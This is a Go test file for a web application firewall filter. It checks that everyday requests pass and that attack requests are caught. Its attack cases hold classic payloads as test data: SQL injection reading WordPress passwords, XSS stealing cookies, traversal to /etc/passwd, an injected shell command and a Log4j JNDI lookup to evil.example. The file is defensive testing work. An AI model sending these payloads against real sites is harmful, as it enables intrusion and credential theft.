// SPDX-License-Identifier: AGPL-3.0-only

package filter

import (
	"fmt"
	"io/fs"
	"net/url"
	"path"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/corazawaf/coraza-coreruleset/v4/tests"
	"go.yaml.in/yaml/v3"

	"github.com/yacineoualid/innkeeper/internal/attackfilter"
)

const browser = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36"

// request makes a question from its first line, its headers and its body.
func request(line, body string, head ...string) *attackfilter.Question {
	method, uri, _ := strings.Cut(line, " ")
	q := &attackfilter.Question{Site: "s", Project: "p", From: "198.51.100.7", Method: method, URI: uri, Proto: "HTTP/2.0", Host: "example.com", Body: []byte(body), Length: int64(len(body))}
	q.Head = []attackfilter.Line{{Name: "User-Agent", Value: browser}, {Name: "Accept", Value: "text/html,*/*;q=0.8"}, {Name: "Accept-Language", Value: "en-GB,en;q=0.9"}}
	for _, h := range head {
		n, v, _ := strings.Cut(h, ": ")
		q.Head = append(q.Head, attackfilter.Line{Name: n, Value: v})
	}
	return q
}

const (
	asForm = "Content-Type: application/x-www-form-urlencoded"
	asJSON = "Content-Type: application/json"
)

// TestHarmless: what people and programs do each day is no attack.
func TestHarmless(t *testing.T) {
	j := NewJudge()
	form := func(kv ...string) string {
		v := url.Values{}
		for i := 0; i < len(kv); i += 2 {
			v.Set(kv[i], kv[i+1])
		}
		return v.Encode()
	}
	for name, q := range map[string]*attackfilter.Question{
		"a page":                      request("GET /blog/2026/12/garden/?utm_source=news&utm_medium=email", ""),
		"a search":                    request("GET /?s=what's+new+in+2026%3F+roses+%26+more", ""),
		"an Irish name":               request("POST /contact", form("name", "Seán O'Brien", "email", "sean@example.ie", "message", "It's me: I'd like 2 or 3 of them, and we've \"no\" hurry; call me on +353 (1) 555-0100."), asForm),
		"a long letter":               request("POST /contact", form("message", strings.Repeat("Dear all, please select a date from the list, and order by Friday. Where do we meet? If all agree, we drop the table by the door.\n", 20)), asForm),
		"a password":                  request("POST /login", form("user", "anna", "password", `x'9$K(;|&"<`), asForm),
		"cookies of many":             request("GET /", "", "Cookie: _ga=GA1.1.1234567890.1700000000; PHPSESSID=0123456789abcdef; cart=%5B%7B%22id%22%3A12%2C%22n%22%3A2%7D%5D; theme=dark"),
		"what came before":            request("GET /a.css", "", "Referer: https://www.google.com/search?q=select+a+rose+from+the+garden"),
		"a program's change":          request("PUT /api/v1/items/12", `{"name":"Rose","price":12.5,"tags":["red","new"],"note":null}`, asJSON),
		"one taken away":              request("DELETE /api/v1/items/12", "", asJSON),
		"GraphQL":                     request("POST /graphql", `{"operationName":"Items","variables":{"first":20},"query":"query Items($first: Int!) { items(first: $first) { id name } }"}`, asJSON),
		"a beacon":                    request("POST /collect", `{"type":"event","payload":{"url":"/a?b=c","referrer":"https://example.org/"}}`, "Content-Type: text/plain;charset=UTF-8"),
		"numbers of visits":           request("POST /api/send", `{"type":"event","payload":{"website":"3c20756f-fe5e-465e-83f7-e7a49e061303","hostname":"example.com","screen":"1920x1080","language":"en-GB","title":"What's new – Garden","url":"/","referrer":""}}`, asJSON),
		"a picture":                   request("POST /upload", "--b1\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\nMy rose\r\n--b1\r\nContent-Disposition: form-data; name=\"f\"; filename=\"rose (1).jpg\"\r\nContent-Type: image/jpeg\r\n\r\n\xff\xd8\xff\xe0<?php system('x') ?>", "Content-Type: multipart/form-data; boundary=b1"),
		"from the panel to WordPress": request("POST /.innkeeper/login", "ticket=4"+strings.Repeat("7K", 21), asForm),
		"a hook":                      request("POST /hooks/pay", `{"id":"evt_1","object":"event","data":{"object":{"amount":1200,"description":"Order #12 (2 x Rose)","metadata":{}}}}`, asJSON, "Stripe-Signature: t=1700000000,v1=5257a869e7ecebeda32affa62cdca3fa51cad7e77a0e56ff536d0ce8e108d8bd"),
		"signing in by way of others": request("GET /auth/callback?code=4%2F0AfJohXk-abc_DEF&scope=email%20profile%20https%3A%2F%2Fwww.googleapis.com%2Fauth%2Fuserinfo.email&state=eyJhIjoxfQ%3D%3D", ""),
		"a feed reader":               {Site: "s", From: "2001:db8::1", Method: "GET", URI: "/feed/", Proto: "HTTP/1.1", Host: "example.com", Head: []attackfilter.Line{{Name: "User-Agent", Value: "FreshRSS/1.27.1 (Linux; https://freshrss.org)"}, {Name: "Accept", Value: "*/*"}}},
		"a file by curl":              {Site: "s", From: "198.51.100.7", Method: "PUT", URI: "/files/a.txt", Proto: "HTTP/1.1", Host: "example.com", Head: []attackfilter.Line{{Name: "User-Agent", Value: "curl/8.14.1"}, {Name: "Accept", Value: "*/*"}, {Name: "Expect", Value: "100-continue"}}, Length: 5e6, Body: []byte("hello")},
		"a part of a film":            request("GET /film.mp4", "", "Range: bytes=1048576-"),
	} {
		if found, err := j.Look(q); err != nil || len(found) != 0 {
			t.Errorf("%s: %+v, %v", name, found, err)
		}
	}
}

func TestAttacks(t *testing.T) {
	j := NewJudge()
	for name, tc := range map[string]struct {
		q     *attackfilter.Question
		rule  int
		where string
	}{
		"a question for the database":    {request("GET /?id=1%27%20UNION%20SELECT%20user_pass%20FROM%20wp_users--", ""), 942100, "field id"},
		"in a form":                      {request("POST /login", "user=admin'+OR+'1'%3D'1&password=x", asForm), 942100, "field user"},
		"in JSON":                        {request("POST /api", `{"a":{"b":["x","1' OR '1'='1"]}}`, asJSON), 942100, "field json.a.b.1"},
		"in JSON that is cut off":        {request("POST /api", `{"a":"<script>alert(1)</script>`+strings.Repeat("x", 100), asJSON), 941100, "field json"},
		"in JSON that is called text":    {request("POST /api", ` {"a":"1' OR '1'='1"}`, "Content-Type: text/plain"), 942100, "field json.a"},
		"in XML":                         {request("POST /xmlrpc.php", `<?xml version="1.0"?><a><b>1' UNION SELECT 1,2,3 FROM users--</b></a>`, "Content-Type: text/xml"), 942100, "field xml.b"},
		"in a part of a form":            {request("POST /upload", "--b1\r\nContent-Disposition: form-data; name=\"t\"\r\n\r\n<script>alert(document.cookie)</script>\r\n--b1--", "Content-Type: multipart/form-data; boundary=b1"), 941100, "field t"},
		"a program as a picture":         {request("POST /upload", "--b1\r\nContent-Disposition: form-data; name=\"f\"; filename=\"rose.php\"\r\n\r\nx\r\n--b1--", "Content-Type: multipart/form-data; boundary=b1"), 933110, "name of a file"},
		"a file of the server":           {request("GET /download?f=../../../../etc/passwd", ""), 930120, "field f"},
		"by its path":                    {request("GET /..%2f..%2f..%2fetc%2fpasswd", ""), 930100, "address"},
		"a command":                      {request("GET /ping?host=127.0.0.1;cat+/etc/passwd", ""), 932160, "field host"},
		"log4j in the browser's name":    {request("GET /a.png", "", "User-Agent: ${jndi:ldap://evil.example/a}"), 944150, "header User-Agent"},
		"in a cookie":                    {request("GET /", "", "Cookie: id=1' UNION SELECT user_pass FROM wp_users--"), 942100, "cookie id"},
		"a program that looks for holes": {request("GET /", "", "User-Agent: sqlmap/1.9#stable (https://sqlmap.org)"), 913100, "header User-Agent"},
		"a copy of the settings":         {request("GET /wp-config.php.bak", ""), 0, "address"},
		"Next.js without its check":      {request("GET /admin", "", "X-Middleware-Subrequest: middleware"), 920450, "header X-Middleware-Subrequest"},
	} {
		found, err := j.Look(tc.q)
		i := slices.IndexFunc(found, func(f Finding) bool { return f.Rule == tc.rule || tc.rule == 0 })
		if err != nil || i < 0 || found[i].Where != tc.where {
			t.Errorf("%s: %+v, %v", name, found, err)
		}
		// Those who make an exception of all that was found let it in, at this path alone.
		for _, f := range found {
			tc.q.Exceptions = append(tc.q.Exceptions, attackfilter.Exception{Rule: f.Rule, Path: cleanPath(tc.q.URI)})
		}
		if again, err := j.Look(tc.q); err != nil || len(again) != 0 {
			t.Errorf("%s, as an exception: %+v, %v", name, again, err)
		}
		for i := range tc.q.Exceptions {
			tc.q.Exceptions[i].Path = "/elsewhere"
		}
		if again, _ := j.Look(tc.q); len(again) != len(found) {
			t.Errorf("%s, as an exception elsewhere: %+v", name, again)
		}
	}
}

// TestWordPress: what an editor does is no attack in a WordPress.
func TestWordPress(t *testing.T) {
	j := NewJudge()
	content := `<!-- wp:paragraph -->\n<p>The <strong>roses</strong>, and <a href=\"https://example.com/what?a=1&amp;b=2\">what they need</a>. Select one from the shop.</p>\n<!-- /wp:paragraph -->\n<!-- wp:html --><iframe src=\"https://www.youtube.com/embed/x\"></iframe><script>var a = 1;</script><!-- /wp:html -->`
	save := request("POST /wp-json/wp/v2/posts/12?_locale=user", `{"id":12,"title":"Garden","content":"`+content+`","status":"publish"}`, asJSON, "X-WP-Nonce: abcdef0123", "X-HTTP-Method-Override: PUT")
	if found, err := j.Look(save); err != nil || len(found) == 0 {
		t.Errorf("elsewhere, it is one: %+v, %v", found, err)
	}
	save.WordPress = true
	if found, err := j.Look(save); err != nil || len(found) != 0 {
		t.Errorf("saving an article: %+v, %v", found, err)
	}
	attack := request("GET /?id=1%27%20UNION%20SELECT%20user_pass%20FROM%20wp_users--", "")
	attack.WordPress = true
	if found, err := j.Look(attack); err != nil || len(found) == 0 {
		t.Errorf("an attack on a WordPress: %+v, %v", found, err)
	}
}

// TestHeadsKept: the same headers are looked at once.
func TestHeadsKept(t *testing.T) {
	j, now := NewJudge(), time.Now()
	j.now = func() time.Time { return now }
	bad := request("GET /a", "", "User-Agent: sqlmap/1.9")
	for range 2 {
		if found, err := j.Look(bad); err != nil || len(found) != 1 {
			t.Fatalf("%+v, %v", found, err)
		}
	}
	if _, err := j.Look(request("GET /b?c=d", "x=y", "User-Agent: sqlmap/1.9", asForm)); err != nil || len(j.heads) != 1 {
		t.Errorf("%d kept, %v", len(j.heads), err)
	}
	if _, err := j.Look(request("GET /a", "", "User-Agent: sqlmap/1.8")); err != nil || len(j.heads) != 2 {
		t.Errorf("%d kept, %v", len(j.heads), err)
	}
}

// TestRulesOwnAttacks: of the attacks that the rules' makers test with, at least so many are
// found. The rest needs stricter levels, or an answer to look at.
func TestRulesOwnAttacks(t *testing.T) {
	type file struct {
		Tests []struct {
			Stages []struct {
				Input struct {
					Headers map[string]string `yaml:"headers"`
					Method  string            `yaml:"method"`
					URI     string            `yaml:"uri"`
					Data    string            `yaml:"data"`
					Encoded string            `yaml:"encoded_request"`
				} `yaml:"input"`
				Output struct {
					Log struct {
						Expect []int `yaml:"expect_ids"`
					} `yaml:"log"`
				} `yaml:"output"`
			} `yaml:"stages"`
		} `yaml:"tests"`
	}
	j := NewJudge()
	n, all, found := 0, map[string]int{}, map[string]int{}
	err := fs.WalkDir(tests.FS, ".", func(p string, _ fs.DirEntry, err error) error {
		group := path.Base(path.Dir(p))
		if err != nil || !strings.HasSuffix(p, ".yaml") || !strings.HasPrefix(group, "REQUEST-9") {
			return err
		}
		b, err := fs.ReadFile(tests.FS, p)
		if err != nil {
			return err
		}
		var f file
		if err := yaml.Unmarshal(b, &f); err != nil {
			return fmt.Errorf("%s: %w", p, err)
		}
		for _, x := range f.Tests {
			for _, s := range x.Stages {
				in := s.Input
				if in.Encoded != "" || in.Method == "" || len(s.Output.Log.Expect) == 0 {
					continue
				}
				// One in four says as much, in a quarter of the time.
				if n++; n%4 != 0 {
					continue
				}
				q := request(in.Method+" "+in.URI, in.Data)
				if in.Data != "" && in.Headers["Content-Type"] == "" {
					q.Head = append(q.Head, attackfilter.Line{Name: "Content-Type", Value: "application/x-www-form-urlencoded"})
				}
				for k, v := range in.Headers {
					if k != "Accept" {
						q.Head = append(q.Head, attackfilter.Line{Name: k, Value: v})
					}
				}
				hit, err := j.Look(q)
				if err != nil {
					return err
				}
				if all[group]++; len(hit) > 0 {
					found[group]++
				}
			}
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	for group, least := range map[string]int{
		"REQUEST-930-APPLICATION-ATTACK-LFI": 75, "REQUEST-932-APPLICATION-ATTACK-RCE": 60, "REQUEST-933-APPLICATION-ATTACK-PHP": 85,
		"REQUEST-941-APPLICATION-ATTACK-XSS": 90, "REQUEST-942-APPLICATION-ATTACK-SQLI": 50, "REQUEST-944-APPLICATION-ATTACK-JAVA": 65,
	} {
		if got := 100 * found[group] / max(1, all[group]); got < least {
			t.Errorf("%s: %d of %d are found, less than %d percent", group, found[group], all[group], least)
		} else {
			t.Logf("%s: %d of %d", group, found[group], all[group])
		}
	}
}

func BenchmarkLook(b *testing.B) {
	j := NewJudge()
	cookies := "Cookie: _ga=GA1.1.1234567890.1700000000; wordpress_logged_in_0123456789abcdef=admin%7C1701209600%7Cabcdefghijklmnopqrstuvwxyz0123456789ABCDEFG%7C0123456789abcdef0123456789abcdef; PHPSESSID=0123456789abcdef"
	for name, q := range map[string]*attackfilter.Question{
		"page":     request("GET /blog/2026/12/garden/?utm_source=news&utm_medium=email", "", cookies),
		"form-16K": request("POST /contact", "message="+strings.Repeat("Hello+there%2C+I+read+your+post+about+the+garden.+", 330), asForm, cookies),
	} {
		b.Run(name, func(b *testing.B) {
			for b.Loop() {
				if _, err := j.Look(q); err != nil {
					b.Fatal(err)
				}
			}
		})
	}
}
